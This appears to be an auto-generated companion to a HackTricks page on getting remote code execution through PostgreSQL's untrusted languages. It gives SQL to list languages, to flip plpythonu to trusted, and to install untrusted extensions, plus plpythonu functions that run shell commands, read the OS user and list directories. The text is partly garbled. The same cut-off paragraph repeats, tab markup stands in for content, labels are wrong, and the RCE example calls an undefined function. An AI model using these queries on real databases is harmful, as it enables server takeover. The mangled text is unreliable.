# RCE with PostgreSQL Languages

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E09816BEA00DF959`
> Repository: shishirsub10/hacktricks
> Original path: pentesting-web/sql-injection/postgresql-injection/rce-with-postgresql-languages.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/sql-injection/postgresql-injection/rce-with-postgresql-languages.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

The PostgreSQL database you got access to may have different scripting languages installed that you could abuse to execute arbitrary code. You can get them running: Most of the scripting languages you can install in PostgreSQL have 2 flavours: the trusted and the untrusted. The untrusted will have a name ended in "u" and will be the version that will allow you to execute code and use other interesting functions. This are languages that if installed are interesting: plpythonu plpython3u plperlu pljavaU plrubyu ... (any other programming language using an insecure version) {% hint style="warning" %} If you find that an interesting language is installed but untrusted by PostgreSQL (lanpltrusted

## Concept

The PostgreSQL database you got access to may have different scripting languages installed that you could abuse to execute arbitrary code. You can get them running: Most of the scripting languages you can install in PostgreSQL have 2 flavours: the trusted and the untrusted. The untrusted will have a name ended in "u" and will be the version that will allow you to execute code and use other interesting functions. This are languages that if installed are interesting: plpythonu plpython3u plperlu pljavaU plrubyu ... (any other programming language using an insecure version) {% hint style="warning" %} If you find that an interesting language is installed but untrusted by PostgreSQL (lanpltrusted

## Objective

Reproduce the documented solution for RCE with PostgreSQL Languages and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- PostgreSQL Languages
- PostgreSQL Languages (command 2)
- PostgreSQL Languages (command 3)
- plpythonu/plpython3u

## Tools

python, file

## Phases

### analysis: PostgreSQL Languages

The PostgreSQL database you got access to may have different scripting languages installed that you could abuse to execute arbitrary code. You can get them running: Most of the scripting languages you can install in PostgreSQL have 2 flavours: the trusted and the untrusted. The untrusted will have a name ended in "u" and will be the version that will allow you to execute code and use other interesting functions. This are languages that if installed are interesting: plpythonu plpython3u plperlu p

Documented artifact:
\dL *

SELECT lanname,lanpltrusted,lanacl FROM pg_language;

### analysis: PostgreSQL Languages (command 2)

The PostgreSQL database you got access to may have different scripting languages installed that you could abuse to execute arbitrary code. You can get them running: Most of the scripting languages you can install in PostgreSQL have 2 flavours: the trusted and the untrusted. The untrusted will have a name ended in "u" and will be the version that will allow you to execute code and use other interesting functions. This are languages that if installed are interesting: plpythonu plpython3u plperlu p

Documented artifact:
UPDATE pg_language SET lanpltrusted=true WHERE lanname='plpythonu';
# To check your permissions over the table pg_language
SELECT * FROM information_schema.table_privileges WHERE table_name = 'pg_language';

### analysis: PostgreSQL Languages (command 3)

The PostgreSQL database you got access to may have different scripting languages installed that you could abuse to execute arbitrary code. You can get them running: Most of the scripting languages you can install in PostgreSQL have 2 flavours: the trusted and the untrusted. The untrusted will have a name ended in "u" and will be the version that will allow you to execute code and use other interesting functions. This are languages that if installed are interesting: plpythonu plpython3u plperlu p

Documented artifact:
CREATE EXTENSION plpythonu;
CREATE EXTENSION plpython3u;
CREATE EXTENSION plperlu;
CREATE EXTENSION pljavaU;
CREATE EXTENSION plrubyu;

### analysis: plpythonu/plpython3u

{% tabs %} {% tab title="RCE" %} {% tab title="Get OS user" %} {% tab title="List dir" %} {% tab title="Find W folder" %} {% tab title="Find File" %} {% tab title="Find executables" %} {% tab title="Find exec by subs" %} {% tab title="Read" %} {% tab title="Get perms" %} {% tab title="Request" %} {% endtabs %}

Documented artifact:
CREATE OR REPLACE FUNCTION exec (cmd text)
RETURNS VARCHAR(65535) stable
AS $$
    import os
    return os.popen(cmd).read()
    #return os.execve(cmd, ["/usr/lib64/pgsql92/bin/psql"], {})
$$
LANGUAGE 'plpythonu';

SELECT cmd("ls"); #RCE with popen or execve

### analysis: plpythonu/plpython3u (command 2)

{% tabs %} {% tab title="RCE" %} {% tab title="Get OS user" %} {% tab title="List dir" %} {% tab title="Find W folder" %} {% tab title="Find File" %} {% tab title="Find executables" %} {% tab title="Find exec by subs" %} {% tab title="Read" %} {% tab title="Get perms" %} {% tab title="Request" %} {% endtabs %}

Documented artifact:
CREATE OR REPLACE FUNCTION get_user (pkg text)
RETURNS VARCHAR(65535) stable
AS $$
    import os
    return os.getlogin()
$$
LANGUAGE 'plpythonu';

SELECT get_user(""); #Get user, para is useless

### analysis: plpythonu/plpython3u (command 3)

{% tabs %} {% tab title="RCE" %} {% tab title="Get OS user" %} {% tab title="List dir" %} {% tab title="Find W folder" %} {% tab title="Find File" %} {% tab title="Find executables" %} {% tab title="Find exec by subs" %} {% tab title="Read" %} {% tab title="Get perms" %} {% tab title="Request" %} {% endtabs %}

Documented artifact:
CREATE OR REPLACE FUNCTION lsdir (dir text)
RETURNS VARCHAR(65535) stable
AS $$
    import json
    from os import walk
    files = next(walk(dir), (None, None, []))
    return json.dumps({"root": files[0], "dirs": files[1], "files": files[2]})[:65535]
$$
LANGUAGE 'plpythonu';

SELECT lsdir("/"); #List dir

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `pentesting-web/sql-injection/postgresql-injection/rce-with-postgresql-languages.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/sql-injection/postgresql-injection/rce-with-postgresql-languages.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
